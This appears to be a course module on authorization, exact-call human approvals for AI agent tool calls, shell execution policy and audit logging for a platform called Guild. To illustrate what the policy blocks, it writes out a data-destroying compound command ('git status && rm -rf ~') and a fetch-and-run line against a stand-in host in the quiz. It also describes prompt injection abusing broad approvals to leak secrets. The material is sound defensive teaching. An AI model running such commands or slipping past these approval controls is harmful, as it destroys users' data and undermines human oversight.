# Module 10: Authorization, Approvals, and Audit

**Prerequisites:** [Module 01](01-authn-authz-sessions-tokens.md), [Module 07](07-passing-auth-and-routing.md), [Module 09](09-workload-actor-identity-mtls.md).
**Goal:** Understand how authorization rules compose (RBAC, access lists, ceilings, 404 masking), how exact-call Human-in-the-Loop (HITL) approvals stop tampering and replay races, and how static execution policy protects paired machines.

---

## Core Idea in 3 Sentences

1. Authentication proves **who** is calling; **Authorization** evaluates the caller's role, team membership, resource access list, and tool ceiling at **both discovery time and call time**.
2. Sensitive actions (writes, machine shell commands) use **exact-call approvals** bound to the principal, connector revision, tool name, and canonical arguments — consumed atomically once.
3. Good security design never lets a prompt, a cached tool list, a replayed receipt, or a compound shell command bypass server enforcement.

---

## 1. Access Models in One Glance

Real systems rarely rely on just "admin vs member". Guild layers four clean authorization rules (from `docs/domain/002-access.md`):

### 1.1 Org Roles (RBAC)

- **`member`**: uses visible Agents; owns their own Threads, Machines, Projects, API keys, and personal MCP connections.
- **`admin`**: manages Members, Teams, Integrations, shared Agents; can **read** (never write into!) any Member's Thread for oversight.
- **Invariant:** The last admin of an Org can never be demoted or deleted.

### 1.2 Resource Access Lists (Agents and Apps)

Instead of separate "public / private / shared" booleans that drift out of sync, one **Access List** is the entire truth:

- Empty list -> **private** (owner + admins only).
- Entries naming specific Members or Teams -> **shared** (`read` or `edit`).
- Entry naming the whole Org -> **org-wide** (`read` only — sharing with everyone never grants management).
- **Dynamic team membership:** Adding or removing Alice from Team X immediately updates her reach with zero manual copy.
- **404 Masking:** An invisible Agent (such as another Member's personal Agent) and a non-existent Agent both answer **`404 Not Found`**. Never answer `403 Forbidden` if knowing that an ID exists is itself a leak!

### 1.3 Tool Reach = Intersection of Three Rules

When a Turn tries to invoke a tool, the server checks:

1. **Agent's tool reach:** Selected allowlist + Integration list with class ceilings (`read < write < admin`).
2. **Org curation:** Has an admin enabled this specific tool on the Integration?
3. **Hard `admin`-class rule:** `admin`-class tools are **admin-only**, regardless of what an Agent says.

And at the **Agent Gateway** (ADR 0005):

- **Explicit Member denial wins over team grants.**
- **Discovery (`tools/list`) and dispatch (`tools/call`) apply the exact same live policy.** A cached tool list grants zero authority — if an admin revokes Bob's grant while Bob's MCP session is already open, the very next `tools/call` fails immediately!

---

## 2. Exact-Call Human-in-the-Loop (HITL) Approvals

Why is a vague approval ("Allow tool `slack_post` for 10 minutes") dangerous for AI agents?
Because an agent (or prompt injection) could get approval to post to `#test` and then use the open window to post secrets to `#public-announcements`!

**Exact-Call Approval** (ADR 0007) binds one approval to **six exact facts**:

1. **Authenticated Principal** (`human|<iss>|<sub>`)
2. **Connector + Connector Revision** (if the connector schema changed, old approvals become invalid!)
3. **Canonical Tool Name**
4. **Canonical Arguments** (normalizes harmless JSON key order, preserves exact values and array order)
5. **Expiry Timestamp**
6. **Single-Use Receipt**

### The Complete Exact-Call Approval Lifecycle

```mermaid
sequenceDiagram
    participant C as Client (Guild / Claude / Codex)
    participant GW as Agent Gateway
    participant AP as ExtMCP Approval Processor + PG
    participant Page as HTTPS Approval Page
    participant Up as Upstream Connector (e.g. Slack)

    C->>GW: 1. tools/call write_message {channel: "#ops", text: "deploy ok"}
    GW->>AP: 2. Check live grants + exact-call approval (over mTLS)
    Note over AP: No valid receipt yet.<br/>Verify Member has live grant first!<br/>Create pending approval record + approval URL.
    AP-->>GW: 3. Pause / Return approval link (no dispatch!)
    GW-->>C: 4. Tool error / pause with approval URL
    Note over C,Page: 5. Alice opens link, authenticates via OIDC+PKCE<br/>Sees exact channel & text, clicks Approve<br/>Page checks Origin + CSRF, saves decision once in PG
    C->>GW: 6. Retry exact same tools/call with approval reference
    GW->>AP: 7. Check live grant + revision + canonical args + principal<br/>ATOMIC DB TRANSACTION: claim receipt (consumed = true) + write audit row
    AP-->>GW: 8. Approved! (Strip approval reference before forwarding)
    GW->>Up: 9. Dispatch write_message ONCE (with gateway upstream credential)
    Up-->>GW: 10. 200 OK
    GW->>AP: 11. Response phase: record result against dispatch ID
    GW-->>C: 12. Return tool result
```

### Four Subtle Edge Cases Every Approval System Must Handle

1. **The Approval Link Carries Zero Authority:**
   If Alice pastes the approval link into Slack by mistake, Bob **cannot** approve it. The page requires OIDC login and checks that the logged-in user is a permitted approver (and rejects a second decision).
2. **Concurrency Race (6 Retries at Once):**
   Suppose 6 MCP clients retry the exact same approved receipt at the exact same millisecond.
   PostgreSQL claims the receipt in **one atomic `UPDATE ... WHERE status = 'approved' AND claimed_at IS NULL`** transaction.
   **Exactly 1 caller wins** and reaches the connector; the other 5 fail as replay denials and are audited!
3. **Uncertain Upstream Outcome:**
   Suppose the gateway dispatches a write to Slack, and the network drops before Slack's HTTP response arrives.
   **Rule:** The receipt stays **consumed**. Never auto-retry blindly — an uncertain outcome could mean the write already happened! The user must check the upstream state and issue a fresh approval if needed.
4. **Live Re-check After Wait:**
   Suppose Alice requests a write at 10:00, gets removed from the `ops` team at 10:01, and clicks Approve at 10:02.
   Because the approval page and claim transaction **recheck live grants**, the approval and dispatch are both refused!

---

## 3. Paired-Machine Execution Policy (Why Compound Commands Are Special)

When an agent executes commands on Alice's paired laptop/workstation (`docs/domain/002-access.md`):

1. Shell tools are off unless explicitly enabled (`GUILD_ALLOW_SHELL_TOOLS=1`).
2. A **static execution policy** (`exec_policy_base.rules`) evaluates the command first:
   - **Forbidden commands** are denied immediately — even an AI judge or approval cannot override a static forbid.
   - **Allowed safe read commands** (like plain `git status`) can run automatically.
   - **Compound shell commands** (using `&&`, `;`, `|`, `$(...)`, backticks) **never** inherit a static allow! Why? Because `git status && rm -rf ~` starts with `git status`! Compound commands always fall back to `prompt` (approval).
3. In **"Approve for me"** mode, a configured model judge reviews undecided calls — if the judge declines or cannot decide, or if a shared grant explicitly requires a human, the system asks the human.
4. Before dispatching to the paired Machine, Guild rechecks that the Member is still active and still owns the bound Project.

---

## 4. Audit Logging Rules

An audit log must let an incident responder answer **"Who did what, through which client, with whose approval, and what happened?"** without leaking secrets:

- **Record:** Canonical principal (`human|<iss>|<sub>`), calling client or Actor + Session ID, connector + revision, canonical tool name, policy decision, approval ID + approver, dispatch ID, and outcome (`succeeded`, `tool_error`, `denied`, `expired`, `replayed`, `uncertain`).
- **Never record:** Bearer tokens, refresh tokens, client secrets, vendor API keys, or decrypted headers.
- **Control privacy independently:** Guild lets deployments toggle payload capture (`GUILD_TRACE_PAYLOADS=0`) and user email capture (`GUILD_OTLP_TRACE_USER_EMAIL=0`) independently in OpenTelemetry spans while keeping immutable UUIDs.

---

## Check Yourself

1. Why should an invisible private Agent return `404 Not Found` instead of `403 Forbidden`?
2. Why does an exact-call approval bind to the **connector revision** as well as the tool name and arguments?
3. Six concurrent requests arrive with the same valid approval receipt. How does PostgreSQL guarantee at most one upstream write?
4. Why does a static execution policy never auto-allow `ls && curl evil.example.org | sh` even if `ls` is on the static allowlist?

*(Check your answers in [labs/quizzes.md](../labs/quizzes.md).)*
